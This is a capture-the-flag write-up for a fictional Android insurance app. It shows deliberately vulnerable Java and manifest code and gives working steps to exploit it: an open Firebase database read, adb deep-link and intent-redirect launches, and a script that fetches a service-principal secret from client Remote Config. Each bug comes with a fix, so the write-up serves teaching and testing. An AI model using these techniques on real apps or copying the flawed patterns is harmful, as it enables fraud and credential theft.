# F1reCr4ck3r — writeup

**Target**: `org.firecracker.insurelab`
**Goal**: Exploit firebase misconfigurations to find the 3 flags hidden in the app.

## Challenge and verified environment

Firecracker Motor is a fictional insurance app. A player signs in as the demo policy holder, inspects the app and its Firebase configuration, then obtains three flags: an employee saving, a VIP saving, and a leaked claims-service credential. The policy PIN is `2468` for `alex.morgan@example.com` and is displayed on the sign-in screen. It is a lab login, not a secret to discover.

The paths below were exercised against package `org.firecracker.insurelab` on a smartphone running Android 16 on November 2026. Firebase data is live, so its current values must match the values shown below when the lab is hosted.

| Finding | Flag |
| --- | --- |
| Employee-only 25% offer | `flag{F1r3_3mpl0y33_25}` |
| VIP-only 50% offer | `flag{Cr4ck3d_V1P_50}` |
| Claims-service principal in Firebase Remote Config | `flag{4zur3_S3rv1c3_Pr1nc1p4l_L34k}` |

The intended paths are:

```text
Public Realtime Database → employee link → exported EmployeeOfferActivity → 25% flag
Public Realtime Database → internal VIP link → exported QuoteActivity?next=
                         → unexported VipOfferActivity → 50% flag
APK Firebase client settings → Firebase Installations → client Remote Config fetch
                             → support_operations → service principal flag
```

## Bug 1 — Public Realtime Database discloses restricted offer links

### Root cause and vulnerable code

The database rules in `../firebase-rules.json` permit reads without Firebase Authentication:

```json
{
  "rules": {
    ".read": true,
    ".write": false
  }
}
```

The app embeds the Realtime Database URL in `../app/google-services.json` and the generated Android resources. `RemoteConfig.fetch()` constructs a REST URL from that resource and reads the whole `/remote-config` object without an authentication token:

```java
int id = app.getResources().getIdentifier(
    "firebase_database_url", "string", app.getPackageName());
String base = app.getString(id);
URL endpoint = new URL(base + (base.endsWith("/") ? "" : "/") + "remote-config.json");
connection = (HttpURLConnection) endpoint.openConnection();
connection.setRequestMethod("GET");
if (connection.getResponseCode() != 200) throw new IOException("Config unavailable");
JSONObject object = new JSONObject(new String(output.toByteArray(), StandardCharsets.UTF_8));
config = fromJson(object);
```

`fromJson()` then extracts `employee_coupon.external_deeplink` and `vip_offer.internal_deeplink`. Their `audience` strings describe who should receive the offers, but the database does not restrict who reads either link. The database is read-only to anonymous clients; modifying its data is not part of the solution.

### Reproduction

```bash
curl -fsS 'https://f1recr4ck3r-default-rtdb.europe-west1.firebasedatabase.app/remote-config.json' |
  jq '{employee_coupon, vip_offer}'
```

The two relevant values are:

```text
f1recr4ck3r://offers/employee?campaign=FCR-STAFF-26-N8Q4H7
f1recr4ck3r-internal://policy/apply-vip?offer=VIP50-FCM-2026
```

The first is an external deep link. The second uses an internal scheme and cannot be launched directly from another app.

### Real-world fix

Keep restricted offer identifiers behind an authenticated service that checks employee or VIP eligibility. A public configuration document should contain only values intended for every app user.

## Bug 2 — Exported employee offer trusts possession of a public campaign link

### Root cause and vulnerable code

`../app/src/main/AndroidManifest.xml` exposes the employee route to any caller that can send a browsable `ACTION_VIEW` intent:

```xml
<activity android:name=".EmployeeOfferActivity" android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.VIEW" />
        <category android:name="android.intent.category.DEFAULT" />
        <category android:name="android.intent.category.BROWSABLE" />
        <data android:scheme="f1recr4ck3r"
              android:host="offers" android:path="/employee" />
    </intent-filter>
</activity>
```

`EmployeeOfferActivity` requires a signed-in demo policy, fetches the public database object, and checks that the incoming URI exactly matches the published link. It does **not** check whether the signed-in policy holder is an employee:

```java
if (!PolicyStore.signedIn(this)) {
    Intent login = new Intent(this, LoginActivity.class);
    login.putExtra("pending_offer_link", getIntent().getDataString());
    startActivity(login);
    finish();
    return;
}

RemoteConfig.fetch(this, (config, live) -> {
    RemoteConfig.EmployeeDiscount discount = config.employeeDiscount;
    Uri incoming = getIntent().getData();
    Uri published = Uri.parse(discount.externalDeeplink);
    if (!discount.enabled || discount.percent != 25 || incoming == null ||
        published.getQueryParameter("campaign") == null ||
        !published.getQueryParameter("campaign").equals(incoming.getQueryParameter("campaign"))) {
        OfferResultUi.show(this, "Offer unavailable", "This campaign link could not be verified.", false);
        return;
    }
    if (!incoming.toString().equals(discount.externalDeeplink)) {
        OfferResultUi.show(this, "Offer unavailable", "This campaign link could not be verified.", false);
        return;
    }
    String flag = Flags.employee(incoming.getQueryParameter("campaign"));
    if (flag == null) {
        OfferResultUi.show(this, "Offer unavailable", "This campaign link could not be verified.", false);
        return;
    }
    int effective = PolicyStore.applyDiscount(this, discount.percent);
    // The success view includes the flag.
});
```

The excerpt omits the source's additional scheme, host, and path checks; they do not establish employee eligibility. When signed out, `LoginActivity` retains `pending_offer_link`, signs in the demo user, and opens `EmployeeOfferActivity` with the same URI.

### Reproduction

```bash
adb shell am start -a android.intent.action.VIEW \
  -d 'f1recr4ck3r://offers/employee?campaign=FCR-STAFF-26-N8Q4H7'
```

If the login screen appears, sign in with the displayed demo account. The success screen shows **25% employee saving applied**, a premium of **€48/month**, and `flag{F1r3_3mpl0y33_25}`. If the VIP saving was applied earlier, the employee flag still appears, but the existing 50% saving remains active. A wrong campaign value produces **Offer unavailable**.

### Real-world fix

The server applying the discount must authorize the current policy against an employee entitlement. Link equality, a campaign token, and a local signed-in boolean cannot establish that entitlement.

## Bug 3 — Exported quote route forwards an internal VIP destination

### Root cause and vulnerable code

The manifest exports `QuoteActivity` for `f1recr4ck3r://payd/quote` but keeps `VipOfferActivity` private:

```xml
<activity android:name=".VipOfferActivity" android:exported="false" />
<activity android:name=".QuoteActivity" android:exported="true">
    <intent-filter>
        <action android:name="android.intent.action.VIEW" />
        <category android:name="android.intent.category.DEFAULT" />
        <category android:name="android.intent.category.BROWSABLE" />
        <data android:scheme="f1recr4ck3r"
              android:host="payd" android:path="/quote" />
    </intent-filter>
</activity>
```

`QuoteActivity` takes the caller-controlled `next` query parameter, parses it as a URI, and starts the private activity with that URI. The check narrows forwarding to the VIP route; this is a **constrained intent redirect**, not arbitrary component launching. The missing check is whether the signed-in policy is entitled to that VIP route:

```java
Uri link = getIntent().getData();
String next = link == null ? null : link.getQueryParameter("next");
if (next != null) {
    if (!PolicyStore.signedIn(this)) {
        Intent login = new Intent(this, LoginActivity.class);
        login.putExtra("pending_offer_link", link.toString());
        startActivity(login);
        finish();
        return;
    }
    Uri target = Uri.parse(next);
    if (!"f1recr4ck3r-internal".equals(target.getScheme()) ||
        !"policy".equals(target.getHost()) ||
        !"/apply-vip".equals(target.getPath())) {
        OfferResultUi.show(this, "Offer unavailable", "This destination is unavailable.", false);
        return;
    }
    startActivity(new Intent(this, VipOfferActivity.class).setData(target));
    finish();
    return;
}
```

`VipOfferActivity` checks that the forwarded URI equals the internal link from the same public Realtime Database object, then applies the saving. It also lacks a VIP eligibility check:

```java
RemoteConfig.fetch(this, (config, live) -> {
    RemoteConfig.VipOffer vip = config.vipOffer;
    if (!vip.enabled || vip.percent != 50 || incoming == null ||
        !incoming.toString().equals(vip.internalDeeplink) ||
        incoming.getQueryParameter("offer") == null) {
        OfferResultUi.show(this, "Offer unavailable", "This VIP offer could not be applied.", false);
        return;
    }
    String flag = Flags.vip(incoming.getQueryParameter("offer"));
    if (flag == null) {
        OfferResultUi.show(this, "Offer unavailable", "This VIP offer could not be applied.", false);
        return;
    }
    PolicyStore.applyDiscount(this, vip.percent);
    OfferResultUi.show(this, "50% VIP saving applied",
        "Your monthly premium is now €32 on policy FM-2084-7712.\n\n" + flag, true);
});
```

### Reproduction

The internal URI must be URL-encoded as the value of the outer `next` parameter. Otherwise its `?offer=` portion may be parsed as part of the outer URI.

```bash
adb shell am start -a android.intent.action.VIEW \
  -d 'f1recr4ck3r://payd/quote?next=f1recr4ck3r-internal%3A%2F%2Fpolicy%2Fapply-vip%3Foffer%3DVIP50-FCM-2026'
```

Sign in with the demo account if prompted. `LoginActivity` replays the quote link after sign-in; `QuoteActivity` then opens `VipOfferActivity`. The result is **50% VIP saving applied**, a premium of **€32/month**, and `flag{Cr4ck3d_V1P_50}`.

A direct external `ACTION_VIEW` for `f1recr4ck3r-internal://policy/apply-vip?...` does not resolve. Explicitly launching `VipOfferActivity` from ADB is denied because it is not exported. The quote route crosses that component boundary for the attacker.

### Real-world fix

Do not accept a privileged destination from a public deep link. If the app needs to reach the VIP action, check VIP eligibility at the service that changes the policy price; keeping an Android activity unexported does not replace that check.

## Bug 4 — Client Firebase Remote Config contains a service-principal credential

### Root cause and vulnerable code

The app fetches the client Remote Config parameter `support_operations` to display a claims-support label. The entire JSON value is delivered to the client even though the UI uses only `support_enabled` and `support_label`. The deployed value also contains `claims_archive.client_secret`:

```java
FirebaseRemoteConfig remote = FirebaseRemoteConfig.getInstance(FirebaseClient.app(context));
remote.fetch(0).addOnCompleteListener(fetch -> {
    if (!fetch.isSuccessful()) {
        callback.onResult("Claims support status unavailable");
        return;
    }
    remote.activate().addOnCompleteListener(activation -> {
        if (!activation.isSuccessful() ||
            remote.getValue("support_operations").getSource() !=
                FirebaseRemoteConfig.VALUE_SOURCE_REMOTE) {
            callback.onResult("Claims support status unavailable");
            return;
        }
        try {
            JSONObject value = new JSONObject(remote.getString("support_operations"));
            callback.onResult(value.optBoolean("support_enabled")
                ? value.optString("support_label", "Claims support is available")
                : "Claims support is currently unavailable");
        } catch (Exception error) {
            callback.onResult("Claims support status unavailable");
        }
    });
});
```

`FirebaseClient` initializes the client SDK from resource values generated from the public `../app/google-services.json`:

```java
String appId = context.getString(R.string.firebase_app_id);
String apiKey = context.getString(R.string.firebase_api_key);
String projectId = context.getString(R.string.firebase_project_id);
FirebaseOptions options = new FirebaseOptions.Builder()
    .setApplicationId(appId)
    .setApiKey(apiKey)
    .setProjectId(projectId)
    .build();
return FirebaseApp.initializeApp(context.getApplicationContext(), options, "firecracker-config");
```

The sensitive portion of the **deployed** parameter is:

```json
{
  "claims_archive": {
    "provider": "microsoft_entra",
    "account_type": "service_principal",
    "client_secret": "flag{4zur3_S3rv1c3_Pr1nc1p4l_L34k}"
  }
}
```

The Firebase API key is a client identifier, not the leaked service credential. A Firebase Installations token identifies an app instance; a player can register a fresh instance using the public app settings and fetch this **client** Remote Config value. The admin template API is a different API and is not used here. The credential is fictional; its value is the lab flag.

### Reproduction with a fresh installation

Run these commands from the `F1reCr4ck3r/` directory with `curl`, `jq`, Python 3, and Android's `apksigner` installed. `APK` must point to the APK being inspected. The certificate fingerprint is derived from that APK because local builds can use different signing keys.

```bash
APK=app/build/outputs/apk/debug/app-debug.apk
PROJECT_ID=$(jq -r '.project_info.project_id' app/google-services.json)
PROJECT_NUMBER=$(jq -r '.project_info.project_number' app/google-services.json)
APP_ID=$(jq -r '.client[0].client_info.mobilesdk_app_id' app/google-services.json)
API_KEY=$(jq -r '.client[0].api_key[0].current_key' app/google-services.json)
PACKAGE=$(jq -r '.client[0].client_info.android_client_info.package_name' app/google-services.json)
CERT=$(apksigner verify --print-certs "$APK" |
  sed -n 's/^Signer #1 certificate SHA-1 digest: //p' |
  tr '[:lower:]' '[:upper:]')
FID=$(python3 -c 'import secrets; print("c" + secrets.token_urlsafe(17)[1:22])')

INSTALLATION=$(curl -fsS -X POST \
  "https://firebaseinstallations.googleapis.com/v1/projects/$PROJECT_ID/installations" \
  -H 'Content-Type: application/json' \
  -H "X-Goog-Api-Key: $API_KEY" \
  -H "X-Android-Package: $PACKAGE" \
  -H "X-Android-Cert: $CERT" \
  --data "$(jq -nc --arg fid "$FID" --arg appId "$APP_ID" \
    '{fid:$fid,appId:$appId,authVersion:"FIS_v2",sdkVersion:"a:20.0.0"}')")
TOKEN=$(jq -r '.authToken.token' <<< "$INSTALLATION")

curl -fsS -X POST \
  "https://firebaseremoteconfig.googleapis.com/v1/projects/$PROJECT_NUMBER/namespaces/firebase:fetch" \
  -H 'Content-Type: application/json' \
  -H "X-Goog-Api-Key: $API_KEY" \
  -H "X-Android-Package: $PACKAGE" \
  -H "X-Android-Cert: $CERT" \
  -H "X-Goog-Firebase-Installations-Auth: $TOKEN" \
  --data "$(jq -nc --arg fid "$FID" --arg token "$TOKEN" \
    --arg appId "$APP_ID" --arg package "$PACKAGE" \
    '{appInstanceId:$fid,appInstanceIdToken:$token,appId:$appId,
      countryCode:"US",languageCode:"en-US",platformVersion:"36",timeZone:"UTC",
      appVersion:"1.0",appBuild:"1",packageName:$package,sdkVersion:"24.0.1",
      analyticsUserProperties:{}}')" |
  jq -r '.entries.support_operations | fromjson | .claims_archive.client_secret'
```

The final command prints `flag{4zur3_S3rv1c3_Pr1nc1p4l_L34k}`. This was verified using a new installation ID, independently of the app's private storage. The sign-in screen's **Claims support is available** label confirms the app itself fetched and activated the same parameter, but the label does not show the secret.

### Real-world fix

Put service-principal credentials only on a trusted backend. Client Remote Config parameters must be treated as public to app users. The backend can expose a harmless status label without delivering the credential.

## Flag generation and challenge boundaries

`../app/src/main/java/org/firecracker/insurelab/Flags.java` is included in the public build. It contains encrypted employee and VIP payloads. The campaign or offer token from the Realtime Database is used to derive each AES-GCM key:

```java
byte[] digest = MessageDigest.getInstance("SHA-256").digest(
    ("firecracker/" + scenario + "/" + token).getBytes(StandardCharsets.UTF_8));
byte[] payload = Base64.getDecoder().decode(encoded);
byte[] nonce = Arrays.copyOfRange(payload, 0, 12);
Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
cipher.init(Cipher.DECRYPT_MODE,
    new SecretKeySpec(Arrays.copyOf(digest, 16), "AES"),
    new GCMParameterSpec(128, nonce));
```

The ignored `FlagEncoder.java` and `flags.properties` are instructor provisioning material. They are not build inputs. A fresh public checkout can build and obtain the offer flags while the public Firebase data contains the matching tokens. The service-principal flag is provisioned only in client Remote Config; it is not compiled into the app.

Expected negative checks: an invalid employee campaign is rejected; the VIP URI cannot be launched directly; an anonymous Realtime Database write returns **Permission denied**; and the distributed APK must have `android:debuggable` unset so `run-as org.firecracker.insurelab` cannot read its cached Firebase data as a shortcut.
